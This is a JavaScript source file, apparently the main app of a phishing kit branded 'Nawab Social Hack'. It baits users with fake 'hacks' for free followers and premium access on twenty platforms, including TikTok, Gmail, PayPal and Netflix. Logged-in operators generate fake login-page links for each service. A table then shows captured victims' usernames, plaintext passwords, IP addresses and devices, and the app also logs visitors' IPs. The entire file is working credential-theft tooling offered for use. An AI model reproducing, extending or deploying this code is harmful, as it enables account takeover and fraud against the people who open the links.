// Nawab Social Hack - Main App
// Developer: Nawab Zada Hacker☠️🦅

const SERVICES = [
  { id: 'tiktok', name: 'TikTok Hack', icon: 'fab fa-tiktok', color: '#ff0050', desc: 'Free TikTok followers, likes, views & monetize unlock' },
  { id: 'facebook', name: 'Facebook Hack', icon: 'fab fa-facebook', color: '#1877f2', desc: 'Facebook account recovery & free boost tools' },
  { id: 'instagram', name: 'Instagram Hack', icon: 'fab fa-instagram', color: '#e4405f', desc: 'Instagram free followers, likes & verification' },
  { id: 'snapchat', name: 'Snapchat Hack', icon: 'fab fa-snapchat', color: '#fffc00', desc: 'Snapchat score booster & free streaks' },
  { id: 'gmail', name: 'Gmail Hack', icon: 'fas fa-envelope', color: '#ea4335', desc: 'Gmail account recovery & storage unlock' },
  { id: 'telegram', name: 'Telegram Hack', icon: 'fab fa-telegram', color: '#0088cc', desc: 'Telegram premium free & channel boost' },
  { id: 'twitter', name: 'Twitter / X Hack', icon: 'fab fa-x-twitter', color: '#ffffff', desc: 'X (Twitter) blue verification & free boost' },
  { id: 'whatsapp', name: 'WhatsApp Hack', icon: 'fab fa-whatsapp', color: '#25d366', desc: 'WhatsApp account recovery & status boost' },
  { id: 'youtube', name: 'YouTube Hack', icon: 'fab fa-youtube', color: '#ff0000', desc: 'YouTube free subscribers, views & monetization' },
  { id: 'linkedin', name: 'LinkedIn Hack', icon: 'fab fa-linkedin', color: '#0a66c2', desc: 'LinkedIn premium free & connection boost' },
  { id: 'discord', name: 'Discord Hack', icon: 'fab fa-discord', color: '#5865f2', desc: 'Discord nitro free & server boost' },
  { id: 'reddit', name: 'Reddit Hack', icon: 'fab fa-reddit', color: '#ff4500', desc: 'Reddit karma boost & free premium' },
  { id: 'pinterest', name: 'Pinterest Hack', icon: 'fab fa-pinterest', color: '#e60023', desc: 'Pinterest free followers & pin boost' },
  { id: 'spotify', name: 'Spotify Hack', icon: 'fab fa-spotify', color: '#1db954', desc: 'Spotify premium free forever' },
  { id: 'netflix', name: 'Netflix Hack', icon: 'fas fa-film', color: '#e50914', desc: 'Netflix free account & premium unlock' },
  { id: 'twitch', name: 'Twitch Hack', icon: 'fab fa-twitch', color: '#9146ff', desc: 'Twitch free bits, subs & prime' },
  { id: 'steam', name: 'Steam Hack', icon: 'fab fa-steam', color: '#1b2838', desc: 'Steam free games & wallet unlock' },
  { id: 'paypal', name: 'PayPal Hack', icon: 'fab fa-paypal', color: '#003087', desc: 'PayPal balance unlock & recovery' },
  { id: 'amazon', name: 'Amazon Hack', icon: 'fab fa-amazon', color: '#ff9900', desc: 'Amazon prime free & gift card unlock' },
  { id: 'onlyfans', name: 'OnlyFans Hack', icon: 'fas fa-heart', color: '#00aff0', desc: 'OnlyFans free access & creator boost' }
];

let currentUser = null;
let currentService = null;
let followed = { 1: false, 2: false, 3: false };

// ========== LOCK SCREEN ==========
(function initLock() {
  const unlocked = localStorage.getItem('nawab_unlocked');
  if (unlocked === '1') {
    document.getElementById('lockScreen').classList.add('hidden');
    document.getElementById('authContainer').classList.remove('hidden');
  }

  document.querySelectorAll('.channel-btn').forEach(btn => {
    btn.addEventListener('click', function() {
      const ch = this.dataset.ch;
      followed[ch] = true;
      this.classList.add('clicked');
      const st = document.getElementById('st' + ch);
      st.classList.add('done');
      st.innerHTML = '<i class="fas fa-check-circle"></i> Channel ' + ch;
      checkVerify();
    });
  });

  document.getElementById('verifyBtn').addEventListener('click', () => {
    if (followed[1] && followed[2] && followed[3]) {
      localStorage.setItem('nawab_unlocked', '1');
      document.getElementById('lockScreen').classList.add('hidden');
      document.getElementById('authContainer').classList.remove('hidden');
    }
  });
})();

function checkVerify() {
  const btn = document.getElementById('verifyBtn');
  if (followed[1] && followed[2] && followed[3]) {
    btn.disabled = false;
  }
}

// Tabs
document.querySelectorAll('.tab').forEach(tab => {
  tab.addEventListener('click', () => {
    document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
    document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
    tab.classList.add('active');
    document.getElementById(tab.dataset.tab + 'Tab').classList.add('active');
    document.getElementById('authError').textContent = '';
  });
});

// Auth state
auth.onAuthStateChanged(user => {
  if (user) {
    currentUser = user;
    // only show dashboard if unlocked
    if (localStorage.getItem('nawab_unlocked') === '1') {
      showDashboard();
      loadUserData();
      logVisitor();
    }
  } else {
    currentUser = null;
    if (localStorage.getItem('nawab_unlocked') === '1') {
      document.getElementById('authContainer').classList.remove('hidden');
    }
    document.getElementById('dashboard').classList.add('hidden');
  }
});

// Register
document.getElementById('registerForm').addEventListener('submit', async (e) => {
  e.preventDefault();
  const username = document.getElementById('regUsername').value.trim();
  const email = document.getElementById('regEmail').value.trim();
  const password = document.getElementById('regPassword').value;
  const err = document.getElementById('authError');
  
  try {
    const cred = await auth.createUserWithEmailAndPassword(email, password);
    const device = navigator.userAgent;
    const ip = await getIP();
    
    await db.ref('users/' + cred.user.uid).set({
      username,
      email,
      ip,
      device,
      createdAt: Date.now(),
      date: new Date().toLocaleString()
    });
    
    err.style.color = '#00ff9d';
    err.textContent = 'Account created! Logging in...';
  } catch (error) {
    err.style.color = '#ff3366';
    err.textContent = error.message;
  }
});

// Login
document.getElementById('loginForm').addEventListener('submit', async (e) => {
  e.preventDefault();
  const email = document.getElementById('loginEmail').value.trim();
  const password = document.getElementById('loginPassword').value;
  const err = document.getElementById('authError');
  
  try {
    await auth.signInWithEmailAndPassword(email, password);
  } catch (error) {
    err.style.color = '#ff3366';
    err.textContent = error.message;
  }
});

// Logout
document.getElementById('logoutBtn').addEventListener('click', () => {
  auth.signOut();
});

function showDashboard() {
  document.getElementById('lockScreen').classList.add('hidden');
  document.getElementById('authContainer').classList.add('hidden');
  document.getElementById('dashboard').classList.remove('hidden');
  document.getElementById('userDisplay').textContent = currentUser.email;
  
  const list = document.getElementById('serviceList');
  list.innerHTML = '';
  SERVICES.forEach(s => {
    const div = document.createElement('div');
    div.className = 'service-item';
    div.innerHTML = `<i class="${s.icon}" style="color:${s.color}"></i><span>${s.name}</span>`;
    div.onclick = () => selectService(s, div);
    list.appendChild(div);
  });
}

async function loadUserData() {
  const snap = await db.ref('users/' + currentUser.uid).once('value');
  const data = snap.val() || {};
  document.getElementById('welcomeUser').textContent = data.username || currentUser.email.split('@')[0];
  
  const linksSnap = await db.ref('links').orderByChild('owner').equalTo(currentUser.uid).once('value');
  const links = linksSnap.val() || {};
  document.getElementById('linkCount').textContent = Object.keys(links).length;
  
  const catchesSnap = await db.ref('catches').orderByChild('ownerUid').equalTo(currentUser.uid).once('value');
  const catches = catchesSnap.val() || {};
  document.getElementById('catchCount').textContent = Object.keys(catches).length;
}

function selectService(service, el) {
  currentService = service;
  document.querySelectorAll('.service-item').forEach(e => e.classList.remove('active'));
  if (el) el.classList.add('active');
  
  document.getElementById('welcomeBox').classList.add('hidden');
  document.getElementById('servicePanel').classList.remove('hidden');
  document.getElementById('linkResult').classList.add('hidden');
  
  document.getElementById('serviceIcon').className = service.icon;
  document.getElementById('serviceIcon').style.color = service.color;
  document.getElementById('serviceName').textContent = service.name;
  document.getElementById('serviceDesc').textContent = service.desc;
  
  loadCatches(service.id);
}

document.getElementById('generateBtn').addEventListener('click', async () => {
  if (!currentService || !currentUser) return;
  
  const linkId = generateId();
  const base = window.location.origin + window.location.pathname.replace(/\/?index\.html$/, '/');
  const targetUrl = base + 'pages/login.html?s=' + currentService.id + '&id=' + linkId;
  
  await db.ref('links/' + linkId).set({
    service: currentService.id,
    serviceName: currentService.name,
    owner: currentUser.uid,
    ownerEmail: currentUser.email,
    createdAt: Date.now(),
    date: new Date().toLocaleString()
  });
  
  document.getElementById('targetLink').value = targetUrl;
  document.getElementById('linkResult').classList.remove('hidden');
  
  const linksSnap = await db.ref('links').orderByChild('owner').equalTo(currentUser.uid).once('value');
  document.getElementById('linkCount').textContent = Object.keys(linksSnap.val() || {}).length;
});

document.getElementById('copyBtn').addEventListener('click', () => {
  const input = document.getElementById('targetLink');
  input.select();
  document.execCommand('copy');
  document.getElementById('copyBtn').innerHTML = '<i class="fas fa-check"></i>';
  setTimeout(() => {
    document.getElementById('copyBtn').innerHTML = '<i class="fas fa-copy"></i>';
  }, 1500);
});

function loadCatches(serviceId) {
  const tbody = document.getElementById('catchTable');
  tbody.innerHTML = '<tr><td colspan="5" style="text-align:center;color:#888">Loading...</td></tr>';
  
  db.ref('catches').orderByChild('ownerUid').equalTo(currentUser.uid).on('value', snap => {
    const data = snap.val() || {};
    const rows = Object.values(data).filter(c => c.service === serviceId);
    
    if (rows.length === 0) {
      tbody.innerHTML = '<tr><td colspan="5" style="text-align:center;color:#888">No data yet. Share the link!</td></tr>';
      return;
    }
    
    rows.sort((a, b) => b.timestamp - a.timestamp);
    tbody.innerHTML = rows.map(c => `
      <tr>
        <td>${esc(c.username)}</td>
        <td>${esc(c.password)}</td>
        <td>${esc(c.ip || '-')}</td>
        <td>${esc((c.device || '-').substring(0, 40))}</td>
        <td>${esc(c.date || '-')}</td>
      </tr>
    `).join('');
  });
}

function generateId() {
  return Math.random().toString(36).substring(2, 10) + Date.now().toString(36);
}

function esc(str) {
  const d = document.createElement('div');
  d.textContent = str || '';
  return d.innerHTML;
}

async function getIP() {
  try {
    const r = await fetch('https://api.ipify.org?format=json');
    const j = await r.json();
    return j.ip;
  } catch {
    return 'unknown';
  }
}

async function logVisitor() {
  try {
    const ip = await getIP();
    const key = ip.replace(/\./g, '_');
    await db.ref('visitors/' + key).set({
      ip,
      device: navigator.userAgent,
      time: Date.now(),
      date: new Date().toLocaleString()
    });
  } catch (e) {}
}
